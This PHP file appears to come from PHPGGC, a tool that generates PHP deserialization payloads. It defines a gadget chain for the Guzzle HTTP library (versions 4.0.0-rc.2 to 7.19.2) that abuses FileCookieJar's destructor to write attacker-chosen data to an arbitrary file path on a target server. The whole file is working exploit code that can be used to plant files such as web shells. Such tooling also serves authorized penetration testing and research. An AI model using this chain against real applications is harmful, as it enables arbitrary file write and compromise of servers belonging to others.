<?php

namespace GadgetChain\Guzzle;

class FW1 extends \PHPGGC\GadgetChain\FileWrite
{
    public static $version = '4.0.0-rc.2 <= 7.19.2+';
    public static $vector = '__destruct';
    public static $author = 'cfreal';
    public static $information = '
        Guzzle 8.0.0+ refuses to unserialize FileCookieJar.
    ';

    public function generate(array $parameters)
    {
        $path = $parameters['remote_path'];
        $data = $parameters['data'];

        return new \GuzzleHttp\Cookie\FileCookieJar($path, $data);
    }
}
